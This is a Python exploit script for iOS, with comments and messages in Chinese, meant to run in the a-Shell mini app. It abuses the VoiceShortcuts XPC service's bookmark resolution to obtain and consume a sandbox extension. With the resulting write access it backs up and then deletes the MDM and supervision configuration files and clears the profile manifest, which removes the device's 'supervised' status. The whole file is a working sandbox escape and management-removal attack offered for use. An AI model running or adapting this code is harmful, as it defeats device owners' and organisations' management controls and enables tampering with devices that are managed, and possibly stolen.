#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
hotd0g.py — a-Shell mini (iOS) 版：删除监管（ConfigurationProfiles）

原理与 hotd0g 相同：
  NSXPCConnection -> com.apple.siri.VoiceShortcuts.xpc
  -> resolveBookmarkData -> FPSandboxingURLWrapper（带 sandbox extension scope）
  -> sandbox_extension_consume -> 获得 ConfigurationProfiles 目录的写权限
  -> 备份并删除监管/MDM 状态文件

用法（在 a-Shell mini 里）：
  python3 hotd0g.py probe    只探测权限 + 写测试，不删除任何东西
  python3 hotd0g.py          正式执行：备份后删除监管状态
执行完请断网重启设备。
"""
import ctypes
import os
import plistlib
import shutil
import sys
import time

CFG = '/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles/Library/ConfigurationProfiles'
DEV = '/private/var/mobile/Library/DeviceManagement'
USR = '/private/var/mobile/Library/ConfigurationProfiles'

CORE = ["CloudConfigurationDetails.plist",
        "CloudConfigurationSetAsideDetails.plist",
        "MDM.plist",
        "MDMEvents.plist",
        "MDMAppManagement.plist",
        "ProfileTruth.plist",
        "Truth.plist",
        "ClientTruth.plist"]
MGMT = ["ClientTruth.plist",
        "CloudConfigurationDetails.plist",
        "MDM.plist",
        "MDMEvents.plist",
        "MDMAppManagement.plist",
        "ManagementState.plist"]

SIG = b'v32@?0@"FPSandboxingURLWrapper"8@"NSData"16@"NSError"24'


def log(*a):
    print(*a, flush=True)


# ---------------------------------------------------------------- ctypes + ObjC
o = ctypes.CDLL('/usr/lib/libobjc.A.dylib')
o.objc_getClass.restype = ctypes.c_void_p
o.objc_getClass.argtypes = [ctypes.c_char_p]
o.sel_registerName.restype = ctypes.c_void_p
o.sel_registerName.argtypes = [ctypes.c_char_p]
o.objc_retain.restype = ctypes.c_void_p
o.objc_retain.argtypes = [ctypes.c_void_p]


def cls(n):
    return o.objc_getClass(n.encode())


def sel(n):
    return o.sel_registerName(n.encode())


for _path in ('/System/Library/Frameworks/Foundation.framework/Foundation',
              '/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts',
              '/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices',
              '/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata',
              '/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit',
              '/System/Library/Frameworks/FileProvider.framework/FileProvider'):
    try:
        ctypes.CDLL(_path)
    except OSError as _e:
        log('[warn] cannot load %s: %s' % (_path.rsplit('/', 1)[-1], _e))

M0 = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(('objc_msgSend', o))
M1 = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(('objc_msgSend', o))
MS = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_char_p)(('objc_msgSend', o))
MI = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_ulong)(('objc_msgSend', o))
MB = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_ulong, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(('objc_msgSend', o))
MSTR = ctypes.CFUNCTYPE(ctypes.c_char_p, ctypes.c_void_p, ctypes.c_void_p)(('objc_msgSend', o))
MLEN = ctypes.CFUNCTYPE(ctypes.c_ulong, ctypes.c_void_p, ctypes.c_void_p)(('objc_msgSend', o))
MM4 = ctypes.CFUNCTYPE(None, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(('objc_msgSend', o))

Fnd = ctypes.CDLL('/System/Library/Frameworks/Foundation.framework/Foundation')
Fnd.NSProtocolFromString.restype = ctypes.c_void_p
Fnd.NSProtocolFromString.argtypes = [ctypes.c_void_p]

# ---------------------------------------------------------------- reply block
BD3 = type('BD3', (ctypes.Structure,), {'_fields_': [
    ('reserved', ctypes.c_ulong), ('size', ctypes.c_ulong),
    ('copy', ctypes.c_void_p), ('dispose', ctypes.c_void_p),
    ('signature', ctypes.c_char_p)]})
BLK = type('BLK', (ctypes.Structure,), {'_fields_': [
    ('isa', ctypes.c_void_p), ('flags', ctypes.c_int), ('reserved', ctypes.c_int),
    ('invoke', ctypes.c_void_p), ('descriptor', ctypes.POINTER(BD3))]})

_libsys = ctypes.CDLL('/usr/lib/libSystem.B.dylib')
_GB = ctypes.addressof(ctypes.c_void_p.in_dll(_libsys, '_NSConcreteGlobalBlock'))
REPLY = []
_CB = ctypes.CFUNCTYPE(None, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)
_cb = _CB(lambda b, w, s, e: REPLY.append((o.objc_retain(w) if w else 0, s, e)))
_D3 = BD3(0, 32, None, None, SIG)
_BLK = BLK(_GB, 0x52000000, 0, ctypes.cast(_cb, ctypes.c_void_p).value, ctypes.pointer(_D3))

_SB = ctypes.CDLL('/usr/lib/libSystem.B.dylib')
_SB.sandbox_extension_consume.restype = ctypes.c_int64
_SB.sandbox_extension_consume.argtypes = [ctypes.c_char_p]


# ---------------------------------------------------------------- hotd0g steps
def connect():
    svc = MS(cls('NSString'), sel('stringWithUTF8String:'), b'com.apple.siri.VoiceShortcuts.xpc')
    conn = MI(M0(cls('NSXPCConnection'), sel('alloc')), sel('initWithMachServiceName:options:'), svc, 0)
    pn = MS(cls('NSString'), sel('stringWithUTF8String:'), b'VCVoiceShortcutManagerXPCInterface')
    proto = Fnd.NSProtocolFromString(pn)
    iface = M1(cls('NSXPCInterface'), sel('interfaceWithProtocol:'), proto)
    if conn:
        M1(conn, sel('setRemoteObjectInterface:'), iface)
        M0(conn, sel('resume'))
        proxy = M0(conn, sel('remoteObjectProxy'))
    else:
        proxy = 0
    return conn, proxy


def ns_error_text(e):
    if not e:
        return None
    try:
        ns = M0(e, sel('localizedDescription'))
        txt = MSTR(ns, sel('UTF8String')) if ns else None
        return txt.decode('utf-8', 'replace') if txt else 'error'
    except Exception:
        return 'error'


def resolve(proxy, path):
    """resolveBookmarkData:completion: -> (wrapper, scope NSData, error text)"""
    s = MS(cls('NSString'), sel('stringWithUTF8String:'), path.encode())
    url = M1(cls('NSURL'), sel('fileURLWithPath:'), s)
    bm = MB(url, sel('bookmarkDataWithOptions:includingResourceValuesForKeys:relativeToURL:error:'), 0, None, None, None)
    if not bm:
        return None, None, 'bookmark nil'
    del REPLY[:]
    MM4(proxy, sel('resolveBookmarkData:completion:'), bm, ctypes.addressof(_BLK))
    for _ in range(80):
        if REPLY:
            break
        time.sleep(0.1)
    if not REPLY:
        return None, None, 'no reply within 8s'
    w = REPLY[-1][0]
    e = REPLY[-1][2]
    err = ns_error_text(e)
    if not w:
        return None, None, err or 'nil wrapper'
    k = MS(cls('NSString'), sel('stringWithUTF8String:'), b'scope')
    scope = M1(w, sel('valueForKey:'), k)
    return w, scope, err


def consume(scope):
    if not scope:
        return -1
    ln = MLEN(scope, sel('length'))
    ptr = M0(scope, sel('bytes'))
    if not ptr or not ln:
        return -1
    raw = ctypes.string_at(ptr, ln)
    return _SB.sandbox_extension_consume(raw + b'\x00')


# ---------------------------------------------------------------- cleanup
def remove_entry(path, label, backup_dir):
    try:
        if os.path.islink(path) or os.path.isfile(path):
            os.remove(path)
        elif os.path.isdir(path):
            shutil.rmtree(path)
        else:
            return False
        log('  deleted %s' % label)
        return True
    except Exception as ex:
        log('  delete FAILED %s: %s' % (label, ex))
        return False


def backup_entry(path, label, backup_dir):
    dst = os.path.join(backup_dir, label)
    try:
        os.makedirs(os.path.dirname(dst), exist_ok=True)
        if os.path.isdir(path) and not os.path.islink(path):
            shutil.copytree(path, dst, symlinks=True, dirs_exist_ok=True)
        elif os.path.isfile(path):
            shutil.copy2(path, dst)
    except Exception as ex:
        log('  backup warn %s: %s' % (label, ex))


def clear_payload_manifest(pm):
    if not os.path.isfile(pm):
        return
    try:
        with open(pm, 'rb') as f:
            data = plistlib.load(f)
        if isinstance(data, dict) and data.get('OrderedProfiles'):
            data['OrderedProfiles'] = []
            with open(pm, 'wb') as f:
                plistlib.dump(data, f, fmt=plistlib.FMT_BINARY)
            log('  PayloadManifest: OrderedProfiles cleared')
        else:
            log('  PayloadManifest: nothing to clear')
    except Exception as ex:
        log('  PayloadManifest update failed: %s' % ex)


def clean_root(proxy, root, label, names, backup_dir, probe):
    log('--- %s: %s' % (label, root))
    w, scope, err = resolve(proxy, root)
    if not scope:
        log('  resolve failed: %s' % (err or 'no scope'))
        return False
    ln = MLEN(scope, sel('length'))
    h = consume(scope)
    log('  scope=%d bytes  consume handle=%d' % (ln, h))
    if h <= 0:
        log('  token rejected')
        return False
    writable = os.access(root, os.W_OK)
    log('  access R=%s X=%s W=%s' % (os.access(root, os.R_OK), os.access(root, os.X_OK), writable))
    if not writable:
        log('  directory not writable — skip')
        return False
    try:
        entries = sorted(os.listdir(root))
    except Exception as ex:
        log('  listdir failed: %s' % ex)
        return False
    log('  entries: %s' % ', '.join(entries))

    # 备份全部普通文件（目录递归复制），出问题可手工还原
    for name in entries:
        backup_entry(os.path.join(root, name), os.path.join(label, name), backup_dir)

    if probe:
        tp = os.path.join(root, '.sk_write_probe.tmp')
        try:
            with open(tp, 'w') as f:
                f.write('probe-ok')
            ok = open(tp).read() == 'probe-ok'
            os.remove(tp)
            log('  write probe: %s' % ('OK' if ok else 'content mismatch'))
            return ok
        except Exception as ex:
            log('  write probe FAILED: %s' % ex)
            return False

    # 正式删除
    if names is None:
        targets = entries
    else:
        targets = [n for n in entries if n in names]
    for name in targets:
        remove_entry(os.path.join(root, name), os.path.join(label, name), backup_dir)

    # PayloadManifest 清空 OrderedProfiles
    if label == 'cfg':
        clear_payload_manifest(os.path.join(root, 'PayloadManifest.plist'))

    # 去掉所有 .stub
    for name in entries:
        if name.endswith('.stub'):
            remove_entry(os.path.join(root, name), os.path.join(label, name), backup_dir)
    return True


def main():
    probe = 'probe' in sys.argv[1:]
    log('hotd0g.py  mode=%s' % ('probe' if probe else 'delete'))
    conn, proxy = connect()
    log('VoiceShortcuts connection: conn=%#x proxy=%#x' % (conn or 0, proxy or 0))
    if not proxy:
        log('FAILED: cannot get remoteObjectProxy')
        return
    backup_dir = os.path.join(os.getcwd(), 'supervision_backup_' + time.strftime('%Y%m%d-%H%M%S'))
    os.makedirs(backup_dir, exist_ok=True)

    cfg_ok = clean_root(proxy, CFG, 'cfg', CORE, backup_dir, probe)
    if cfg_ok and not probe:
        # 监管主状态已删，继续清 DeviceManagement / 用户级目录（拿不到权限就跳过）
        try:
            clean_root(proxy, DEV, 'devmgmt', MGMT, backup_dir, False)
        except Exception as ex:
            log('  devmgmt exception: %r' % ex)
        try:
            clean_root(proxy, USR, 'user', None, backup_dir, False)
        except Exception as ex:
            log('  user exception: %r' % ex)

    M0(conn, sel('invalidate'))
    log('backup dir: %s' % backup_dir)
    if probe and cfg_ok:
        log('PROBE OK: 写权限确认无误，未删除任何文件。去掉 probe 再跑一次即可正式删除监管。')
    elif not probe and cfg_ok:
        log('DONE: 监管状态已清除。请断网并重启设备，然后到 设置 首页确认“此 iPhone 受监管”已消失。')
    else:
        log('FAILED: 未能取得 ConfigurationProfiles 的写权限。')


if __name__ == '__main__':
    main()
